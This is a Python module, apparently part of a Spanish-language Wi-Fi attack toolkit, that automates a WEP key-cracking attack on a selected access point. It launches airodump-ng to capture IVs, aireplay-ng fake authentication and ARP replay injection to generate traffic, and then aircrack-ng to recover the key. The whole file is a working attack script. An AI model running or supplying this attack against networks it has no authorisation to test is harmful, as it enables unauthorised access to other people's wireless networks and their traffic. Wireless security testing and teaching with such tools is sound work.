#!/usr/bin/env python3
"""Ataque WEP clasico: captura de IVs con inyeccion ARP y crack con aircrack-ng."""

import os
import time

from utilitis.activeDisable import loadMonitorIface
from utilitis.terminal import launchInTerminal
from utilitis.common import (
    RED, GREEN, YELLOW, GRAY, RESET,
    capturesPath, requireTools, setChannel,
)
from config.logEvent import logEvent


def attackWEP(target):
    """Captura IVs (airodump) + fake auth + ARP replay, luego crackea con aircrack-ng."""
    if not requireTools("airodump-ng", "aireplay-ng", "aircrack-ng"):
        return
    if not target:
        print(f"{RED}[!] No hay red seleccionada.{RESET}")
        return
    iface = loadMonitorIface()
    if not iface:
        print(f"{RED}[!] No hay interfaz en modo monitor.{RESET}")
        return

    bssid = target["bssid"]
    ch = target["ch"]
    essid = target["essid"]
    setChannel(iface, ch)

    outDir = capturesPath()
    safe = bssid.replace(":", "")
    outBase = outDir / f"wep_{safe}"
    for f in outDir.glob(f"wep_{safe}*"):
        try:
            os.remove(f)
        except Exception:
            pass

    print(f"\n{YELLOW}[*] Ataque WEP contra {essid} ({bssid}) canal {ch}.{RESET}")
    print(f"{GRAY}    1) airodump captura IVs  2) fake auth  3) ARP replay para generar trafico.{RESET}")

    # 1. Captura de IVs
    dumpProc = launchInTerminal(
        "WEP: captura de IVs",
        f"airodump-ng --bssid {bssid} --channel {ch} --write {outBase} {iface}",
        keepOpen=True,
    )
    if not dumpProc:
        return
    time.sleep(2)

    # 2. Autenticacion falsa con el AP
    launchInTerminal(
        "WEP: fake auth",
        f"aireplay-ng --fakeauth 30 -a {bssid} {iface}",
        keepOpen=True,
    )
    time.sleep(1)

    # 3. Inyeccion ARP para acelerar la generacion de IVs
    launchInTerminal(
        "WEP: ARP replay",
        f"aireplay-ng --arpreplay -b {bssid} {iface}",
        keepOpen=True,
    )

    logEvent(f"Ataque WEP iniciado contra {bssid}")
    print(f"\n{GRAY}[*] Deja subir el #Data en airodump (idealmente >20000 IVs).{RESET}")
    input("Pulsa ENTER para intentar el crack...")

    capFile = f"{outBase}-01.cap"
    if not os.path.exists(capFile):
        print(f"{RED}[!] No se genero la captura.{RESET}")
        return

    print(f"{YELLOW}[*] Crackeando con aircrack-ng...{RESET}")
    launchInTerminal(
        "WEP: aircrack-ng",
        f"aircrack-ng -b {bssid} '{capFile}'",
        keepOpen=True,
    )
    print(f"{GREEN}[+] aircrack-ng lanzado sobre {capFile}.{RESET}")
    input("\nENTER para volver al menu (deten las ventanas al terminar)...")
